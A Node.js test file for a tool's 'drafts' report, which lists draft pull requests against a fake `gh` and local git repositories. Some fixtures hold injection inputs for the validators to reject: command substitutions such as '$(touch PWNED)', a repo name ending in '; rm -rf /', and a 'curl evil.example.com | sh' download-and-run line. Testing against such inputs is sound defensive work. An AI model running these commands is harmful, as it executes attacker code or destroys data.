#!/usr/bin/env node
// drafts tests (docs/design/drafts.md): throwaway repositories (a bare "origin" with
// refs/pull/N/head, an author clone and the checkout the report runs in) and a fake `gh` on PATH
// that answers the GraphQL queries from a JSON file and logs every call. Nothing here calls
// GitHub. The fixtures are invented.
//   - fetch: the guard admits only reads; gh's pages are split and checked; a failed, refused,
//     timed-out or unreadable page is `unknown` with no partial list; over 200 PRs in one
//     paginated call
//   - deps: the block, hints, malformed lines, cycles with their path, waits on merged or
//     closed PRs resolved in one batched query, blockers ranked
//   - merge: merge-tree names the conflicting files and overrides GitHub's `mergeable`; git too
//     old is unknown; containment by ancestry and by git cherry, never a stack's base
//   - the command: the six next actions, the voided results, the table, --json against
//     docs/drafts.schema.json, the exit codes, and nothing written to GitHub or origin
import { execFileSync, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

let fail = 0; let pass = 0;
const check = (name, ok, detail = '') => { if (ok) pass++; else fail++; console.log(`  ${ok ? '✓' : '✗'} ${name}${ok || !detail ? '' : ` — ${String(detail).slice(0, 1500)}`}`); };
const throws = (fn, re) => { try { fn(); return false; } catch (e) { return re ? re.test(e.message) : true; } };

const TOOL = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const CLI = path.join(TOOL, 'src', 'cli.mjs');
const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'tg-drafts-test-')));
for (const k of Object.keys(process.env)) if (k.startsWith('TRACEGATE')) delete process.env[k];
Object.assign(process.env, { GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t', GIT_CONFIG_NOSYSTEM: '1', HOME: tmp });
fs.writeFileSync(path.join(tmp, '.gitconfig'), '[user]\n\tname = t\n\temail = t@t\n[commit]\n\tgpgsign = false\n[init]\n\tdefaultBranch = main\n');

// ── fixtures ────────────────────────────────────────────────────────────────
// A fake gh. $FAKE_GH_STATE holds { repo, prs: [...], closed: { n: 'MERGED'|'CLOSED'|'ISSUE' },
// failPage, errorsPage, sleep, failResolve }; each PR fixture names its branch in the bare origin
// $FAKE_GH_ORIGIN, and its head oid is read from there as GitHub would.
const GH = `#!/usr/bin/env node
const fs = require('fs'); const { execFileSync } = require('child_process');
const a = process.argv.slice(2);
fs.appendFileSync(process.env.FAKE_GH_LOG, JSON.stringify(a) + '\\n');
const st = JSON.parse(fs.readFileSync(process.env.FAKE_GH_STATE, 'utf8'));
if (st.sleep) Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, st.sleep * 1000);
const arg = (k) => { for (let i = 0; i < a.length - 1; i++) if ((a[i] === '-f' || a[i] === '-F') && a[i + 1].startsWith(k + '=')) return a[i + 1].slice(k.length + 1); return null; };
if (a[0] === 'repo' && a[1] === 'view') { console.log(JSON.stringify({ nameWithOwner: st.repo })); process.exit(0); }
if (a[0] !== 'api' || a[1] !== 'graphql') { console.error('fake gh: refused ' + a.join(' ')); process.exit(9); }
const q = arg('query') || '';
const heads = new Map();
const git = (...x) => execFileSync('git', ['-C', process.env.FAKE_GH_ORIGIN, ...x], { encoding: 'utf8' }).trim();
const head = (b) => { if (!heads.has(b)) heads.set(b, git('rev-parse', 'refs/heads/' + b)); return heads.get(b); };
const node = (p) => {
  const oid = head(p.head);
  const rollupOid = p.rollupOn === 'older' ? git('rev-parse', oid + '^') : oid;
  const rollup = p.rollup ? { state: p.rollup, contexts: { totalCount: (p.contexts || []).length, nodes: (p.contexts || []).map((c) => ({ __typename: 'StatusContext', context: c, state: p.rollup })) } } : null;
  return { number: p.number, title: p.title || ('Change ' + p.number), isDraft: p.isDraft !== false, author: { login: p.author || 'dev-a' },
    createdAt: p.createdAt || new Date(Date.now() - 2 * 864e5).toISOString(), updatedAt: new Date().toISOString(),
    baseRefName: p.base || 'main', headRefName: p.head, headRefOid: oid, body: p.body || '', additions: 10, deletions: 2, changedFiles: 1,
    mergeable: p.mergeable || 'UNKNOWN',
    commits: p.rollupOn === 'unreadable' ? { nodes: [] } : { nodes: [{ commit: { oid: rollupOid, statusCheckRollup: rollup } }] },
    reviews: { nodes: (p.approvals || []).map((l) => ({ author: { login: l }, commit: { oid } })) },
    timelineItems: { nodes: [] } };
};
if (q.includes('pullRequests(')) {
  if (arg('owner') + '/' + arg('name') !== st.repo) { console.error('fake gh: no such repository'); process.exit(1); }
  const all = st.prs.slice().sort((x, y) => x.number - y.number);
  const pages = Math.max(1, Math.ceil(all.length / 100));
  for (let k = 0; k < pages; k++) {
    if (st.failPage === k + 1) { console.error('HTTP 502: Bad Gateway (https://api.example.com/graphql)'); process.exit(1); }
    const page = { data: { repository: { pullRequests: { pageInfo: { hasNextPage: k < pages - 1, endCursor: 'c' + k }, nodes: all.slice(k * 100, k * 100 + 100).map(node) } } } };
    if (st.errorsPage === k + 1) page.errors = [{ message: 'Something went wrong while executing your query.' }];
    process.stdout.write(JSON.stringify(page) + (k % 2 ? '' : '\\n'));
    if (!a.includes('--paginate')) break;
  }
} else if (q.includes('issueOrPullRequest')) {
  if (st.failResolve) { console.error('HTTP 500'); process.exit(1); }
  const repo = {};
  for (const m of q.matchAll(/p(\\d+): issueOrPullRequest\\(number: (\\d+)\\)/g)) {
    const s = (st.closed || {})[m[2]];
    repo['p' + m[1]] = !s ? null : s === 'ISSUE' ? { __typename: 'Issue', number: Number(m[2]), state: 'OPEN' } : { __typename: 'PullRequest', number: Number(m[2]), state: s };
  }
  console.log(JSON.stringify({ data: { repository: repo } }));
} else { console.error('fake gh: unknown query'); process.exit(1); }
`;

const sh = (cwd, ...a) => execFileSync('git', ['-C', cwd, ...a], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();

/** A bare origin, an author clone `dev`, and the checkout `host` the report runs in. */
function makeRepo(name) {
  const dir = path.join(tmp, name);
  const origin = path.join(dir, 'origin.git'); const dev = path.join(dir, 'dev'); const host = path.join(dir, 'host'); const bin = path.join(dir, 'bin');
  fs.mkdirSync(bin, { recursive: true });
  fs.writeFileSync(path.join(bin, 'gh'), GH, { mode: 0o755 });
  execFileSync('git', ['init', '-q', '--bare', '-b', 'main', origin]);
  execFileSync('git', ['clone', '-q', origin, dev], { stdio: 'ignore' });
  const w = (rel, text) => { fs.mkdirSync(path.dirname(path.join(dev, rel)), { recursive: true }); fs.writeFileSync(path.join(dev, rel), text); };
  const commit = (msg, files, env = {}) => {
    for (const [f, t] of Object.entries(files)) w(f, t);
    sh(dev, 'add', '-A');
    execFileSync('git', ['-C', dev, 'commit', '-q', '-m', msg], { env: { ...process.env, ...env } });
    return sh(dev, 'rev-parse', 'HEAD');
  };
  const branch = (b, from = 'main') => sh(dev, 'checkout', '-q', '-B', b, from);
  return { dir, origin, dev, host, bin, commit, branch, state: path.join(dir, 'gh-state.json'), log: path.join(dir, 'gh-log.jsonl') };
}

/** Push every branch, point refs/pull/N/head at each PR's branch, and clone the host checkout. */
function publish(r, prs) {
  sh(r.dev, 'push', '-q', 'origin', '--all');
  const lines = prs.map((p) => `update refs/pull/${p.number}/head ${sh(r.origin, 'rev-parse', `refs/heads/${p.head}`)}`).join('\n') + '\n';
  execFileSync('git', ['-C', r.origin, 'update-ref', '--stdin'], { input: lines });
  if (!fs.existsSync(r.host)) execFileSync('git', ['clone', '-q', r.origin, r.host], { stdio: 'ignore' });
}

function setState(r, st) { fs.writeFileSync(r.state, JSON.stringify(st, null, 1)); fs.writeFileSync(r.log, ''); }
const ghCalls = (r) => fs.readFileSync(r.log, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l));

function drafts(r, args = [], { config = null } = {}) {
  const cfg = config ? path.join(r.dir, 'tracegate.config.json') : null;
  if (cfg) fs.writeFileSync(cfg, JSON.stringify(config));
  const res = spawnSync(process.execPath, [CLI, 'drafts', ...args], {
    cwd: r.host, encoding: 'utf8',
    env: { ...process.env, PATH: `${r.bin}${path.delimiter}${process.env.PATH}`, FAKE_GH_STATE: r.state, FAKE_GH_LOG: r.log, FAKE_GH_ORIGIN: r.origin, ...(cfg ? { TRACEGATE_CONFIG: cfg } : {}) },
  });
  let json = null; if (args.includes('--json')) { try { json = JSON.parse(res.stdout); } catch { /* the check says so */ } }
  return { code: res.status, out: res.stdout, err: res.stderr, json };
}

// ── fetch ───────────────────────────────────────────────────────────────────
console.log('fetch');
const F = await import('../src/drafts/fetch.mjs');
{
  const writes = [
    ['gh', ['pr', 'ready', '5']], ['gh', ['pr', 'merge', '5', '--merge']], ['gh', ['pr', 'close', '5']], ['gh', ['pr', 'edit', '5', '--body', 'x']],
    ['gh', ['pr', 'comment', '5', '--body', 'x']], ['gh', ['api', 'repos/acme/widgets/pulls/5', '-X', 'PATCH']],
    ['gh', ['api', 'graphql', '-f', 'query=mutation { convertPullRequestToDraft(input: {}) { clientMutationId } }']],
    ['gh', ['api', 'graphql', '-X', 'POST', '-f', 'query=query { viewer { login } }']],
    ['git', ['push', 'origin', 'HEAD:main']], ['git', ['push', '--force', 'origin', 'x']], ['git', ['fetch', 'origin', '+refs/pull/*/head:refs/heads/*']],
    ['git', ['fetch', '--prune', 'origin', '+refs/pull/*/head:refs/tracegate/pr/*']], ['git', ['merge', 'origin/main']], ['git', ['update-ref', 'refs/heads/main', 'x']],
  ];
  const refused = writes.filter(([c, a]) => throws(() => F.guard(c, a), /only reads/));
  check('guard: refuses every write (gh pr ready/merge/close/edit/comment, REST writes, mutations, git push, a fetch outside refs/tracegate/)', refused.length === writes.length,
    writes.filter((w) => !refused.includes(w)).map((w) => w.flat().join(' ')).join('; '));
  check('guard: admits the reads the report makes', !throws(() => F.guard('gh', ['api', 'graphql', '--paginate', '-f', 'owner=a', '-f', `query=${F.OPEN_PRS_QUERY}`]))
    && !throws(() => F.guard('git', ['fetch', '--no-tags', 'origin', '+refs/pull/*/head:refs/tracegate/pr/*', '+refs/heads/main:refs/tracegate/base/main']))
    && !throws(() => F.guard('git', ['merge-tree', '--write-tree', 'a', 'b'])) && !throws(() => F.guard('git', ['cherry', 'a', 'b'])));
  check('the query carries the rollup commit oid, pageInfo and $endCursor', /commits\(last: 1\) \{ nodes \{ commit \{ oid statusCheckRollup/.test(F.OPEN_PRS_QUERY) && /pageInfo \{ hasNextPage endCursor \}/.test(F.OPEN_PRS_QUERY) && /after: \$endCursor/.test(F.OPEN_PRS_QUERY) && /first: 100/.test(F.OPEN_PRS_QUERY));
  check('splitJson: pages back to back, with or without newlines, and strings holding braces', JSON.stringify(F.splitJson('{"a":"}{"}{"b":[1]}\n{"c":2}\n')) === '[{"a":"}{"},{"b":[1]},{"c":2}]');
  check('splitJson: truncated output throws', throws(() => F.splitJson('{"a":1}{"b":')));
  const sha = 'a'.repeat(40);
  const node = (n) => ({ number: n, isDraft: true, baseRefName: 'main', headRefName: `b${n}`, headRefOid: sha, createdAt: '2027-01-01T00:00:00Z', commits: { nodes: [{ commit: { oid: sha, statusCheckRollup: null } }] } });
  const page = (nodes, more) => ({ data: { repository: { pullRequests: { pageInfo: { hasNextPage: more, endCursor: 'x' }, nodes } } } });
  const ok = F.readPages([page([node(1)], true), page([node(2)], false)]);
  check('readPages: two pages make one list', ok.ok && ok.prs.map((p) => p.number).join() === '1,2' && ok.pages === 2);
  const cut = F.readPages([page([node(1)], true)]);
  check('readPages: a last page that says more follow is unknown, with NO partial list', !cut.ok && cut.prs.length === 0 && /more pages follow/.test(cut.unknown[0]), JSON.stringify(cut));
  const err = F.readPages([{ ...page([node(1)], false), errors: [{ message: 'boom' }] }]);
  check('readPages: a page with errors is unknown, with no list', !err.ok && !err.prs.length && /errors/.test(err.unknown[0]));
  const bad = F.readPages([page([node(1), { number: 'x' }], false)]);
  check('readPages: an unreadable PR node is unknown, not skipped', !bad.ok && !bad.prs.length && /unreadable/.test(bad.unknown[0]));
  check('readRollup: no commit is unreadable; a null rollup is "no checks"; a strange state is unreadable',
    !F.readRollup({ commits: { nodes: [] } }).readable && F.readRollup(node(1)).readable && F.readRollup(node(1)).state === null
    && !F.readRollup({ commits: { nodes: [{ commit: { oid: sha, statusCheckRollup: { state: 'WHATEVER' } } }] } }).readable);
}

// The repository with over 200 PRs, read through the fake gh by the modules themselves.
const B = makeRepo('many');
const B_PRS = [];
{
  B.commit('base', { 'a.txt': 'a\n' });
  for (let i = 0; i < 23; i++) { B.branch(`feat/p${i}`, 'main'); B.commit(`p${i}`, { [`p${i}.txt`]: `${i}\n` }); }
  for (let n = 1; n <= 230; n++) B_PRS.push({ number: n, head: `feat/p${n % 23}`, rollup: 'SUCCESS' });
  publish(B, B_PRS);
}
/** Run `fn` with the fake gh of repo `r` on PATH. */
function withGh(r, fn) {
  const keep = { PATH: process.env.PATH, FAKE_GH_STATE: process.env.FAKE_GH_STATE, FAKE_GH_LOG: process.env.FAKE_GH_LOG, FAKE_GH_ORIGIN: process.env.FAKE_GH_ORIGIN };
  Object.assign(process.env, { PATH: `${r.bin}${path.delimiter}${process.env.PATH}`, FAKE_GH_STATE: r.state, FAKE_GH_LOG: r.log, FAKE_GH_ORIGIN: r.origin });
  try { return fn(); } finally { for (const [k, v] of Object.entries(keep)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; } }
}

console.log('fetch (over the fake gh)');
{
  const q = { owner: 'acme', name: 'many', cwd: B.host };
  setState(B, { repo: 'acme/many', prs: B_PRS });
  const all = withGh(B, () => F.fetchOpenPrs(q));
  check('fetch: over 200 PRs in one paginated call, with no partial page', all.ok && all.prs.length === 230 && all.pages === 3 && ghCalls(B).length === 1 && ghCalls(B)[0].includes('--paginate'),
    `${all.ok} ${all.prs.length} ${all.pages} ${JSON.stringify(all.unknown)} ${ghCalls(B).length}`);
  setState(B, { repo: 'acme/many', prs: B_PRS, failPage: 2 });
  const fp = withGh(B, () => F.fetchOpenPrs(q));
  check('fetch: a page that fails after the first is unknown, with NO partial list', !fp.ok && fp.prs.length === 0 && /502/.test(fp.unknown[0]), JSON.stringify(fp.unknown));
  setState(B, { repo: 'acme/many', prs: B_PRS, errorsPage: 3 });
  const ep = withGh(B, () => F.fetchOpenPrs(q));
  check('fetch: a last page with errors is unknown, with no list', !ep.ok && ep.prs.length === 0 && /page 3/.test(ep.unknown.join()), JSON.stringify(ep.unknown));
  setState(B, { repo: 'acme/many', prs: B_PRS, sleep: 3 });
  const to = withGh(B, () => F.fetchOpenPrs({ ...q, timeoutMs: 1000 }));
  check('fetch: a timed-out query is unknown', !to.ok && !to.prs.length && /timed out after 1 s/.test(to.unknown[0]), JSON.stringify(to.unknown));
  check('fetch: --repo must be <owner>/<name>', !F.resolveRepo('acme/many; rm -rf /', {}).ok && F.resolveRepo('acme/many', {}).name === 'many');
  const h = F.fetchHeads(B.host, all.prs);
  check('fetch: ONE git fetch brings every PR head and each base under refs/tracegate/', h.ok && h.present.size === 23 && h.bases.get('main') === sh(B.origin, 'rev-parse', 'refs/heads/main') && h.dates.size === 23, JSON.stringify({ ok: h.ok, why: h.why, present: h.present.size, dates: h.dates.size }));
  check('fetch: a remote that fails is reported, not read as fine', !F.fetchHeads(B.host, all.prs, { remote: 'nosuch' }).ok && !F.fetchHeads(B.host, all.prs, { remote: '--upload-pack=x' }).ok);
}

// ── deps ────────────────────────────────────────────────────────────────────
console.log('deps');
const D = await import('../src/drafts/deps.mjs');
{
  const b = D.parseBody('Intro\nTracegate-Waits-For: #12, #34\r\nTracegate-Owner: session-3\nTracegate-Draft-Reason: waiting for the schema\nTracegate-Waits-For: #56\n', 9);
  check('block: waits from every line, the owner and the reason', b.waits.join() === '12,34,56' && b.owner === 'session-3' && b.reason === 'waiting for the schema' && !b.malformed.length, JSON.stringify(b));
  const m = D.parseBody('Tracegate-Waits-For: #7, $(touch PWNED), other/repo#3, 12\nTracegate-Owner: $(touch PWNED2)\ntracegate-waits-for: #99\n', 9);
  check('block: only #<digits> counts; anything else on the line is malformed', m.waits.join() === '7' && m.malformed.some((l) => l.includes('$(touch')) && m.malformed.some((l) => l.includes('other/repo#3')) && m.malformed.some((l) => l.endsWith(': 12')), JSON.stringify(m));
  check('block: an owner line that is not a plain name is malformed; the author is the owner', m.owner === null && m.malformed.some((l) => l.startsWith('Tracegate-Owner:')));
  check('block: matched case-sensitively at the start of a line', !m.waits.includes(99) && !D.parseBody('  Tracegate-Waits-For: #5', 1).waits.length);
  check('block: a PR waiting on itself is malformed', D.parseBody('Tracegate-Waits-For: #4', 4).malformed[0]?.includes('itself'));
  const h = D.parseBody('Waits for #3. Depends on #4, blocked by #5 and lands after #6.\nSee other/repo#7 and after #8x.\nTracegate-Waits-For: #4\n', 1);
  check('hints: the older prose is read as unconfirmed, never duplicating a confirmed wait', h.hints.join() === '3,5,6' && h.waits.join() === '4', JSON.stringify(h));

  const g = new Map([
    [1, { waits: [2], hints: [] }], [2, { waits: [3], hints: [] }], [3, { waits: [1], hints: [] }],
    [4, { waits: [], hints: [5] }], [5, { waits: [4], hints: [] }],
    [6, { waits: [7], hints: [] }], [7, { waits: [8], hints: [] }], [8, { waits: [], hints: [] }], [9, { waits: [8], hints: [7] }],
  ]);
  const c = D.findCycles(g);
  check('cycles: found by DFS, reported with their path', c.cycles.length === 2 && c.cycles[0].path.join('>') === '1>2>3>1' && c.cycles[1].path.join('>') === '4>5>4', JSON.stringify(c.cycles));
  check('cycles: a cycle through a hint says so; every PR in one is marked', c.cycles[0].confirmed && !c.cycles[1].confirmed && [1, 2, 3, 4, 5].every((n) => c.inCycle.has(n)) && !c.inCycle.has(6));
  const open = new Set(g.keys());
  check('chain: the nearest open PR by the longest chain', D.longestChain(g, 6, open, c.inCycle).join() === '7,8' && D.longestChain(g, 9, open, c.inCycle).join() === '8');
  const bl = D.rankBlockers(g, [6, 9], open);
  check('blockers: confirmed count first, then hints', bl.map((x) => `${x.pr}:${x.confirmed}+${x.hints}`).join() === '8:2+0,7:1+1', JSON.stringify(bl));

  setState(B, { repo: 'acme/many', prs: [], closed: { 50: 'MERGED', 51: 'CLOSED', 52: 'ISSUE' } });
  const rt = withGh(B, () => D.resolveTargets([50, 51, 52, 53, 50], { owner: 'acme', name: 'many', cwd: B.host }));
  check('resolveTargets: merged, closed and unknown in ONE batched query', rt.states.get(50) === 'merged' && rt.states.get(51) === 'closed' && rt.states.get(52) === 'unknown' && rt.states.get(53) === 'unknown'
    && /issue/.test(rt.unknown.get(52)) && /not found/.test(rt.unknown.get(53)) && ghCalls(B).length === 1, JSON.stringify({ s: [...rt.states], u: [...rt.unknown], calls: ghCalls(B).length }));
  setState(B, { repo: 'acme/many', prs: [], closed: { 50: 'MERGED' }, failResolve: true });
  const rf = withGh(B, () => D.resolveTargets([50], { owner: 'acme', name: 'many', cwd: B.host }));
  check('resolveTargets: a failed lookup is unknown, never merged', rf.states.get(50) === 'unknown' && /failed/.test(rf.unknown.get(50)));
}

// ── merge ───────────────────────────────────────────────────────────────────
console.log('merge');
const M = await import('../src/drafts/merge.mjs');
{
  check('merge-tree: git older than 2.38 (or an unreadable version) is unknown', M.trialMerge(tmp, 'a', 'b', { version: [2, 37] }).state === 'unknown' && M.trialMerge(tmp, 'a', 'b', { version: null }).state === 'unknown');
  check('merge-tree: 2.38 and later are supported', M.mergeTreeSupported([2, 38]) && M.mergeTreeSupported([3, 0]) && !M.mergeTreeSupported([1, 99]));
}

// ── the repository every command test reads ─────────────────────────────────
const R = makeRepo('main');
const daysAgo = (n) => new Date(Date.now() - n * 864e5).toISOString();
const PRS = [];
{
  const { commit, branch } = R;
  commit('base', { 'a.txt': 'one\ntwo\nthree\n', 'b.txt': 'bee\n', 'c.txt': 'sea\n' });
  const add = (b, files, pr, from = 'main', env) => { branch(b, from); commit(b, files, env); if (pr) PRS.push({ head: b, ...pr }); };
  add('feat/small', { 'x.txt': 'x\n' }, { number: 1, rollup: 'SUCCESS' });
  add('feat/big', { 'y.txt': 'y\n' }, { number: 2, isDraft: false, rollup: 'SUCCESS' }, 'feat/small');
  add('feat/z', { 'z.txt': 'z\n' }, { number: 3, rollup: 'SUCCESS' });
  const z = sh(R.dev, 'rev-parse', 'HEAD');
  branch('feat/z-plus'); commit('w', { 'w.txt': 'w\n' }); sh(R.dev, 'cherry-pick', z);
  PRS.push({ head: 'feat/z-plus', number: 4, rollup: 'SUCCESS' });
  add('feat/c1', { 'c1.txt': '1\n' }, { number: 5, body: 'First part.\n\nTracegate-Waits-For: #6\n' });
  add('feat/c2', { 'c2.txt': '2\n' }, { number: 6, body: 'Tracegate-Waits-For: #7\nTracegate-Owner: session-7\nTracegate-Draft-Reason: needs the new table\n' });
  add('feat/c3', { 'c3.txt': '3\n' }, { number: 7, isDraft: false, rollup: 'SUCCESS', title: 'Add the storage table' });
  add('feat/h', { 'h.txt': 'h\n' }, { number: 8, rollup: 'SUCCESS', body: 'This one depends on #7 landing first.' });
  add('feat/y1', { 'y1.txt': '1\n' }, { number: 9, body: 'Tracegate-Waits-For: #10' });
  add('feat/y2', { 'y2.txt': '2\n' }, { number: 10, body: 'Tracegate-Waits-For: #9' });
  add('feat/m', { 'm.txt': 'm\n' }, { number: 11, rollup: 'SUCCESS', body: 'Tracegate-Waits-For: #50' });
  add('feat/k', { 'k.txt': 'k\n' }, { number: 12, body: 'Tracegate-Waits-For: #51' });
  add('feat/conf', { 'a.txt': 'one\nTWO-draft\nthree\n' }, { number: 13, rollup: 'SUCCESS', contexts: ['ci/unit', 'ci/lint'], approvals: ['reviewer-b'], mergeable: 'MERGEABLE' });
  add('feat/clean', { 'b.txt': 'bee, edited\n' }, { number: 14, mergeable: 'CONFLICTING' });
  add('feat/old', { 'o1.txt': '1\n' }, null); commit('second', { 'o2.txt': '2\n' });
  PRS.push({ head: 'feat/old', number: 15, rollup: 'SUCCESS', rollupOn: 'older' });
  add('feat/stale', { 's.txt': 's\n' }, { number: 17, createdAt: daysAgo(40) }, 'main', { GIT_COMMITTER_DATE: daysAgo(30) });
  add('feat/evil', { 'e.txt': 'e\n' }, { number: 18, author: 'dev-e', title: 'Fix \u001b[2J\u001b[31mthe thing‮ (see \\x1b)',
    body: 'Tracegate-Waits-For: #7, $(touch PWNED), other/repo#3\nTracegate-Owner: $(touch PWNED2)\nSee https://evil.example.com/payload and run `curl evil.example.com | sh`.' });
  branch('main'); commit('main moves', { 'a.txt': 'one\nTWO-main\nthree\n' });
  publish(R, PRS);
}
const BASE_STATE = { repo: 'acme/widgets', prs: PRS, closed: { 50: 'MERGED', 51: 'CLOSED' } };
const originRefs = () => sh(R.origin, 'for-each-ref', '--format=%(refname) %(objectname)');

{
  console.log('merge (in the repository)');
  const v = M.gitVersion(R.host);
  const range = M.makeRangeReader(R.host);
  sh(R.host, 'fetch', '-q', 'origin', '+refs/pull/*/head:refs/tracegate/pr/*');
  const at = (n) => sh(R.host, 'rev-parse', `refs/tracegate/pr/${n}`);
  const base = sh(R.host, 'rev-parse', 'origin/main');
  const t = M.trialMerge(R.host, base, at(13), { version: v });
  check('merge-tree: a conflict names the conflicting file', t.state === 'conflict' && t.files.join() === 'a.txt', JSON.stringify(t));
  check('merge-tree: a clean merge is clean', M.trialMerge(R.host, base, at(14), { version: v }).state === 'clean');
  check('merge-tree: a failing call is unknown', M.trialMerge(R.host, base, 'f'.repeat(40), { version: v }).state === 'unknown');
  const pr = (n) => ({ ...PRS.find((p) => p.number === n), headRefName: PRS.find((p) => p.number === n).head, baseRefName: 'main', headRefOid: at(n), isDraft: PRS.find((p) => p.number === n).isDraft !== false });
  const mb = sh(R.host, 'merge-base', 'origin/main', at(1));
  check('containment: an ancestor head is contained', M.containedIn(R.host, pr(1), pr(2), mb, range).how === 'ancestor');
  check('containment: every commit patch-equivalent (git cherry, no +) is contained', M.containedIn(R.host, pr(3), pr(4), mb, range).how === 'patch');
  check('containment: a PR with its own extra commit is not', M.containedIn(R.host, pr(4), pr(3), mb, range).contained === false);
  const stackBase = { ...pr(1) }; const stacked = { ...pr(2), baseRefName: 'feat/small' };
  check('containment: never the base of a stack (the PR stacked on it contains it by construction)', M.findContainer(R.host, stackBase, [stackBase, stacked], mb, range, { present: () => true }) === null);
}

// ── the command ─────────────────────────────────────────────────────────────
console.log('the command');
// A small validator for the keywords docs/drafts.schema.json uses (type, const, enum, required,
// properties, items, oneOf, $ref), as test/fleet.mjs does, so the test needs no dependency.
const SCHEMA = JSON.parse(fs.readFileSync(path.join(TOOL, 'docs', 'drafts.schema.json'), 'utf8'));
function validate(x, sc, at = '$', errs = []) {
  if (sc.$ref) sc = sc.$ref.split('/').slice(1).reduce((o, k) => o[k], SCHEMA);
  if (sc.oneOf) { const ok = sc.oneOf.filter((o) => !validate(x, o, at, []).length); if (ok.length !== 1) errs.push(`${at}: matches ${ok.length} of oneOf`); return errs; }
  const t = x === null ? 'null' : Array.isArray(x) ? 'array' : Number.isInteger(x) ? 'integer' : typeof x;
  const types = [].concat(sc.type ?? []);
  if (types.length && !types.includes(t) && !(t === 'integer' && types.includes('number'))) { errs.push(`${at}: ${t}, wanted ${types}`); return errs; }
  if ('const' in sc && x !== sc.const) errs.push(`${at}: not ${sc.const}`);
  if (sc.enum && !sc.enum.includes(x)) errs.push(`${at}: ${x} not in enum`);
  if (t === 'object') {
    for (const k of sc.required ?? []) if (!(k in x)) errs.push(`${at}: missing ${k}`);
    for (const [k, v] of Object.entries(sc.properties ?? {})) if (k in x) validate(x[k], v, `${at}.${k}`, errs);
  }
  if (t === 'array' && sc.items) x.forEach((y, i) => validate(y, sc.items, `${at}[${i}]`, errs));
  return errs;
}

{
  setState(R, BASE_STATE);
  // A pre-check row for #13's exact (head, base), as the pre-check piece would write it.
  const ledger = path.join(R.host, '.git', 'tracegate'); fs.mkdirSync(ledger, { recursive: true });
  fs.writeFileSync(path.join(ledger, 'precheck-testhost.tsv'), `at\thead\tbase\tjob\tverdict\tminutes\tnote\n${new Date().toISOString()}\t${sh(R.origin, 'rev-parse', 'refs/heads/feat/conf')}\t${sh(R.origin, 'rev-parse', 'refs/heads/main')}\tdrafts-check\tpassed\t3\t\n`);
  const refs0 = originRefs();
  const r = drafts(R, ['--repo', 'acme/widgets', '--json']);
  const j = r.json;
  const by = new Map((j?.drafts ?? []).map((d) => [d.number, d]));
  const act = (n) => by.get(n)?.next?.action;
  check('a complete report exits 0', r.code === 0 && j?.complete === true, `${r.code} ${JSON.stringify(j?.unknown)} ${r.err}`);
  check('only drafts are listed by default', by.size === 15 && !by.has(2) && !by.has(7), [...by.keys()].join());
  check('close: a draft contained in another PR (ancestry), naming it', act(1) === 'close' && by.get(1).next.pr === 2 && /gh pr close 1/.test(by.get(1).next.command), JSON.stringify(by.get(1)?.next));
  check('close: a draft patch-contained (git cherry) in another', act(3) === 'close' && by.get(3).next.pr === 4);
  check('waiting on: a chain names the nearest open PR by the longest chain', act(5) === 'waiting on' && by.get(5).next.pr === 6 && /#6 → #7/.test(by.get(5).next.detail) && act(6) === 'waiting on' && by.get(6).next.pr === 7, JSON.stringify(by.get(5)?.next));
  check('waiting on: a prose hint is unconfirmed, and the draft is never "ready"', act(8) === 'waiting on' && /unconfirmed/.test(by.get(8).next.detail), JSON.stringify(by.get(8)?.next));
  check('ask the owner: every draft in a wait cycle, with its path', act(9) === 'ask the owner' && act(10) === 'ask the owner' && /#9 → #10 → #9/.test(by.get(9).next.detail) && j.cycles.length === 1, JSON.stringify(by.get(9)?.next));
  check('a wait on a merged PR is satisfied and listed as stale', act(11) === 'ready for review' && /drop the stale wait on #50/.test(by.get(11).next.detail) && j.staleWaits.some((w) => w.pr === 11 && w.on === 50), JSON.stringify(by.get(11)?.next));
  check('ask the owner: a wait on a PR closed unmerged', act(12) === 'ask the owner' && /#51, which was closed unmerged/.test(by.get(12).next.detail));
  check('waits on merged or closed PRs are resolved in ONE batched query', ghCalls(R).filter((a) => a.some((x) => x.includes('issueOrPullRequest'))).length === 1, JSON.stringify(ghCalls(R).map((a) => a.slice(0, 3))));
  const d13 = by.get(13);
  check('merge main: #13 conflicts by merge-tree (GitHub says MERGEABLE): merge main naming a.txt', act(13) === 'merge main' && /in a\.txt/.test(d13.next.detail) && d13.merge.github === 'MERGEABLE', JSON.stringify(d13?.merge));
  check('merge main names the statuses, approvals and pre-check it would void', /ci\/unit \(SUCCESS\)/.test(d13?.next.detail) && /ci\/lint/.test(d13?.next.detail) && /approvals: reviewer-b; pre-check: drafts-check \(passed\)/.test(d13?.next.detail)
    && d13.next.voids.statuses.length === 2 && d13.next.voids.approvals.join() === 'reviewer-b', JSON.stringify(d13?.next));
  check('GitHub\'s CONFLICTING on a clean merge makes no decision (shown beside ours)', act(14) === 'run checks' && by.get(14).merge.state === 'clean' && by.get(14).merge.github === 'CONFLICTING');
  check('a rollup for an older head is "none on this head": run checks', act(15) === 'run checks' && by.get(15).checks.on === 'older-head' && /older head/.test(by.get(15).next.detail), JSON.stringify(by.get(15)?.checks));
  check('ask the owner: no push for drafts.staleDays', act(17) === 'ask the owner' && /no push for 30 days/.test(by.get(17).next.detail), JSON.stringify(by.get(17)?.next));
  check('ready for review: checks passed on this head and it waits for nothing', act(4) === 'ready for review' && /gh pr ready 4/.test(by.get(4).next.command));
  check('owner: Tracegate-Owner, else the author', by.get(6).owner === 'session-7' && by.get(6).ownerFrom === 'block' && by.get(5).owner === 'dev-a' && by.get(18).owner === 'dev-e');
  check('the drafts are sorted by next action, then age', j.drafts.map((d) => ACTIONS_IDX(d.next.action)).every((v, i, a) => !i || a[i - 1] <= v));
  check('blockers ranked: confirmed count, then hints', j.blockers[0]?.pr === 7 && j.blockers[0].confirmed === 3 && j.blockers[0].hints === 1 && j.blockers[1]?.pr === 6, JSON.stringify(j.blockers));
